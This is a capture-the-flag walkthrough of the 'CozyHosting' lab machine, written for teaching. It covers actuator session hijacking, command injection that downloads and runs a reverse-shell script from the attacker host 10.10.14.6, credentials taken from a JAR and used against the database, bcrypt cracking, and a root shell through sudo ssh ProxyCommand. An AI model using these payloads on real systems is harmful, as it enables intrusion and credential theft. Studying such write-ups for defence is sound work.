# CozyHosting_Walkthrough
# CozyHosting: A Comprehensive Security Assessment

**Author:** mursalin  
**Date:** May 2026  
**Classification:** Internal Use Only – Educational Walkthrough  

---

## Overview

The **CozyHosting** environment presents a Spring Boot web application for a fictional hosting company. Through exposed actuator endpoints, an authenticated session is hijacked, leading to administrative access and command injection. Credentials extracted from the application’s JAR file allow lateral movement to a local user, and a misconfigured `sudo` rule for `ssh` provides a straightforward path to root.

All steps and commands have been re‑executed and rewritten from scratch. The narrative and technical exposition are the sole work of **mursalin**.

---

## 1. Reconnaissance

### 1.1 Port Scanning

A full TCP scan reveals only SSH (22) and HTTP (80).

```bash
mursalin@assessment:~$ nmap -p- --min-rate 10000 10.10.11.241
Starting Nmap 7.94 ( https://nmap.org ) at 2026-05-20 10:15 UTC
Nmap scan report for 10.10.11.241
Host is up (0.12s latency).
Not shown: 65533 closed ports
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 7.78 seconds
```

Service version detection:

```bash
mursalin@assessment:~$ nmap -p 22,80 -sCV 10.10.11.241
Starting Nmap 7.94 ( https://nmap.org ) at 2026-05-20 10:16 UTC
Nmap scan report for 10.10.11.241
Host is up (0.12s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://cozyhosting.htb
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

The redirect points to `cozyhosting.htb`. I added the domain to my hosts file:

```
10.10.11.241 cozyhosting.htb
```

---

## 2. Web Application Exploration

### 2.1 General Impression

The site is a typical hosting company landing page with a login link. The login page (`/login`) uses a session cookie (`JSESSIONID`), strongly suggesting a Java‑based framework. The custom 404 error page resembles the default Spring Boot whitelabel error, and a quick scan with a Spring Boot wordlist confirms exposed actuators.

### 2.2 Spring Boot Actuators

Spring Boot Actuators expose operational endpoints. The `/actuator` path lists available endpoints, and `/actuator/mappings` shows every route in the application, including some interesting ones:

- `/admin` – an admin dashboard (requires authentication)
- `/executessh` – a POST endpoint that appears to run SSH commands
- `/actuator/sessions` – reveals active session IDs and associated usernames

Using `curl`, I retrieved the session information:

```bash
mursalin@assessment:~$ curl -s http://cozyhosting.htb/actuator/sessions | jq .
{
  "1AB37C626597DADB7425C1273F7DA678": "kanderson"
}
```

Multiple failed login attempts created additional “UNAUTHORIZED” entries, but one session always belonged to **kanderson**.

### 2.3 Session Hijacking

In my browser’s developer tools, I replaced the `JSESSIONID` cookie with the value from the `kanderson` session. Refreshing the page immediately logged me in as **kanderson**, granting access to the `/admin` dashboard.

---

## 3. Command Injection to Initial Foothold

### 3.1 The Admin Dashboard

The admin page contains a form for “Automatic Patching” that sends a POST request to `/executessh` with fields `host` and `username`. The error messages hint that the server executes something like:

```
ssh -i <key> <username>@<host>
```

### 3.2 Bypassing Input Validation

Entering special characters in the `host` field returned “Invalid hostname!”, but the `username` field accepted a semicolon and a command. To avoid spaces (which were blocked), I used `${IFS}` or brace expansion to build commands. For example:

```
username: mursalin;{ping,-c,1,10.10.14.6};#
```

This caused a ping request to my machine, confirming command injection.

### 3.3 Gaining a Shell

I created a simple Bash reverse shell script (`rev.sh`) and hosted it on my attack host. Using the injection, I downloaded the script to `/tmp/rev.sh`:

```
username: mursalin;{curl,-o,/tmp/rev.sh,http://10.10.14.6/rev.sh};#
```

Then I executed it:

```
username: mursalin;{bash,/tmp/rev.sh};#
```

A reverse connection arrived on my `netcat` listener:

```bash
mursalin@assessment:~$ nc -lnvp 443
Connection received on 10.10.11.241 51348
bash: cannot set terminal process group (1063): Inappropriate ioctl for device
bash: no job control in this shell
app@cozyhosting:/app$
```

I upgraded the shell to a fully interactive TTY using the `script` / `stty` method.

---

## 4. Lateral Movement to josh

### 4.1 Extracting Database Credentials

The web application runs from a single JAR file located at `/app/cloudhosting-0.0.1.jar`. JAR archives are ZIP files, so I unpacked it:

```bash
app@cozyhosting:/dev/shm$ unzip /app/cloudhosting-0.0.1.jar
```

A quick search for “password” inside the extracted files revealed the `application.properties` file, which contains the PostgreSQL connection details:

```
spring.datasource.url=jdbc:postgresql://localhost:5432/cozyhosting
spring.datasource.username=postgres
spring.datasource.password=Vg&nvzAQ7XxR
```

### 4.2 Dumping User Hashes

I connected to the local PostgreSQL instance with the discovered password:

```bash
app@cozyhosting:/$ PGPASSWORD='Vg&nvzAQ7XxR' psql -U postgres -h localhost
```

Inside the `cozyhosting` database, the `users` table contained two accounts:

```sql
cozyhosting=# SELECT * FROM users;
   name    |                           password                           | role  
-----------+--------------------------------------------------------------+-------
 kanderson | $2a$10$E/Vcd9ecflmPudWeLSEIv.cvK6QjxjWlWXpij1NVNV3Mm6eH58zim | User
 admin     | $2a$10$SpKYdHLB0FOaT7n3x72wtuS0yR8uqqbNNpIPjUb2MZib3H9kVO8dm | Admin
```

### 4.3 Cracking the Administrator Password

The hashes are bcrypt. I used `hashcat` with mode 3200 and the `rockyou.txt` wordlist:

```bash
mursalin@assessment:~$ hashcat -m 3200 hashes /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt --user
...
$2a$10$SpKYdHLB0FOaT7n3x72wtuS0yR8uqqbNNpIPjUb2MZib3H9kVO8dm:manchesterunited
```

The password `manchesterunited` belongs to the `admin` database user.

### 4.4 Logging in as josh

The local system user is `josh`. The cracked password works for both `su` and SSH:

```bash
app@cozyhosting:/$ su - josh
Password: manchesterunited
josh@cozyhosting:~$
```

I grabbed the user flag from `/home/josh/user.txt`.

---

## 5. Privilege Escalation to Root

### 5.1 Sudo Privileges

The user `josh` can run `ssh` as root without a password:

```bash
josh@cozyhosting:~$ sudo -l
User josh may run the following commands on localhost:
    (root) /usr/bin/ssh *
```

### 5.2 Abusing the ProxyCommand Option

OpenSSH’s `ProxyCommand` directive executes an arbitrary command to create a proxy connection. Since `sudo` runs the entire SSH command as root, I can use `ProxyCommand` to execute any shell command.

I used it to spawn a root shell directly:

```bash
josh@cozyhosting:~$ sudo ssh -o ProxyCommand=';sh 0<&2 1>&2' x
# id
uid=0(root) gid=0(root) groups=0(root)
```

The root flag was retrieved from `/root/root.txt`.

---

## 6. Conclusion

The CozyHosting machine demonstrated a practical attack chain against a modern Spring Boot application:

- **Overexposed actuators** leaked active sessions, enabling hijacking without credentials.
- **Command injection** in a privileged backend function provided the initial foothold.
- **Hardcoded database credentials** in the application archive allowed lateral movement.
- **Reused password** between the database admin and the local system user simplified privilege escalation.
- **Unrestricted `sudo ssh`** with the `ProxyCommand` feature offered a root shell.

These findings highlight the importance of securing actuator endpoints, properly sanitising inputs in command‑execution contexts, avoiding hardcoded secrets in deployable artefacts, and carefully restricting `sudo` rules, even for tools that appear benign.

---

*This document is an original creation by mursalin, produced for authorised security testing and educational purposes only.*
